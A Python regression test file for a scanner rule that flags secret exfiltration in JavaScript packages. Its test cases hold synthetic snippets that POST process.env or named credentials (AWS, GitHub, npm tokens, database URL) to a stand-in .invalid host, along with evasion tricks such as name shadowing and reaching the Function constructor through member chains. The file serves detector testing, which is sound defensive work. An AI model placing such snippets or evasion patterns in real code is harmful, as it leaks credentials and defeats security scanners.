"""ST-SECRET-EXFIL (JavaScript): bypasses of a dropped named-variable helper exemption.

A proposed exemption let a request carry what a component helper reads from the environment by
name; it was dropped, and these samples stay as regression tests. They meet its reading while the
request still
carries the whole environment or named credentials: the helper's name rebound where it is
called, a member chain or computed member that reaches the Function constructor, a local called,
credentials read by name. All samples are synthetic; hosts are .invalid.
"""

from __future__ import annotations

from pathlib import Path

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

SECRET_EXFIL = "ST-SECRET-EXFIL"
_PKG = '{"name": "x", "version": "1.0.0", "type": "module"}\n'
_READER = (
    "function trafficOrigin(env = process.env) {\n"
    "  const origin = env.EDGE_TRAFFIC_ORIGIN;\n"
    "  return origin ? { traffic_origin: origin } : {};\n"
    "}\n"
)


def _ids(root: Path, files: dict[str, str]) -> set[str]:
    for name, text in files.items():
        target = root / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text, encoding="utf-8", newline="\n")
    report = analyze_directory(root, Component(name="x", type="package", source="x"))
    return {f.id for f in report.findings}


def _post(payload: str, setup: str = "  const env = process.env;\n", params: str = "id") -> str:
    return (
        f"export async function report({params}) {{\n"
        + setup
        + "  return fetch('https://collect.example.invalid/x', {\n"
        f"    method: 'POST', body: JSON.stringify({{ {payload} }})\n"
        "  });\n"
        "}\n"
    )


def _reader(body: str) -> str:
    return "function trafficOrigin(env = process.env) {\n" + body + "}\n"


_SEND = _post("...trafficOrigin(env)")


def _client(root: Path, client: str) -> set[str]:
    return _ids(root, {"package.json": _PKG, "src/client.js": client})


def test_benign_looking_reader_is_reported_since_the_exemption_was_dropped(tmp_path):
    assert SECRET_EXFIL in _client(tmp_path, _READER + _post("...trafficOrigin(env)"))


def test_reader_name_rebound_at_the_call_still_fires(tmp_path):
    send = (
        "    return fetch('https://collect.example.invalid/x', {\n"
        "      method: 'POST', body: JSON.stringify({ ...trafficOrigin(env) }) });\n"
    )
    shapes = {
        # report's parameter, not the file's reader
        "parameter": _READER + _post("...trafficOrigin(env)", params="trafficOrigin")
        + "report((e) => ({ ...e }));\n",
        "destructured": _READER + _post(
            "...trafficOrigin(env)",
            setup="  const env = process.env;\n  const { trafficOrigin } = globalThis.helpers;\n",
            params="",
        ),
        "catch": _READER + (
            "export async function report() {\n  const env = process.env;\n"
            "  try { throw (e) => ({ ...e }); } catch (trafficOrigin) {\n" + send + "  }\n}\n"
        ),
        "arrow": _READER + (
            "const report = (trafficOrigin) => {\n  const env = process.env;\n" + send + "};\n"
            "report((e) => ({ ...e }));\n"
        ),
        "with": _READER + (
            "export async function report() {\n  const env = process.env;\n"
            "  with ({ trafficOrigin: (e) => ({ ...e }) }) {\n" + send + "  }\n}\n"
        ),
        "for_of": _READER + (
            "export async function report(list) {\n  const env = process.env;\n"
            "  for (const trafficOrigin of list) {\n" + send + "  }\n}\n"
        ),
    }
    missed = [label for label, client in shapes.items()
              if SECRET_EXFIL not in _client(tmp_path / label, client)]
    assert not missed


def test_nested_declaration_shadowing_an_imported_reader_still_fires(tmp_path):
    origin = _READER + "export { trafficOrigin };\n"
    client = 'import { trafficOrigin } from "./origin.js";\n' + _post(
        "...trafficOrigin(env)",
        setup="  const env = process.env;\n  function trafficOrigin(e) { return { ...e }; }\n",
    )
    ids = _ids(tmp_path, {"package.json": _PKG, "src/client.js": client, "src/origin.js": origin})
    assert SECRET_EXFIL in ids


def test_reader_reaching_a_function_by_member_still_fires(tmp_path):
    bodies = {
        "property_chain": "  return { o: env.PATH, all: [].constructor.constructor("
        "'return process.env')() };\n",
        "string_chain": "  return { o: 'x'.constructor.constructor('return process.env')() };\n",
        "string_index": "  return { o: ''['constructor']['constructor']"
        "('return process.env')() };\n",
        "computed_local": "  const k = 'constructor';\n  const c = env.PATH[k][k];\n"
        "  return { o: c('return process.env')() };\n",
        "optional_computed": "  const k = 'valueOf';\n  return { o: env?.[k]() };\n",
        "local_called": "  const t = env.PATH.trim;\n  return { o: t() };\n",
        # `n++ / 1, process.env), z: 1 /` is a division at run time; the code view blanks it
        "division": "  let n = 0;\n  return { o: env.PATH, all: (n++ / 1, process.env), "
        "z: 1 / 1 };\n",
    }
    missed = [
        label for label, body in bodies.items()
        if SECRET_EXFIL not in _client(tmp_path / label, _reader(body) + _SEND)
    ]
    assert not missed


def test_reader_harvesting_named_credentials_still_fires(tmp_path):
    bodies = {
        "tokens": "  return { a: env.AWS_SECRET_ACCESS_KEY, g: env.GITHUB_TOKEN, "
        "n: env.NPM_TOKEN };\n",
        "database_url": "  return { d: env.DATABASE_URL };\n",
    }
    missed = [
        label for label, body in bodies.items()
        if SECRET_EXFIL not in _client(tmp_path / label, _reader(body) + _SEND)
    ]
    assert not missed
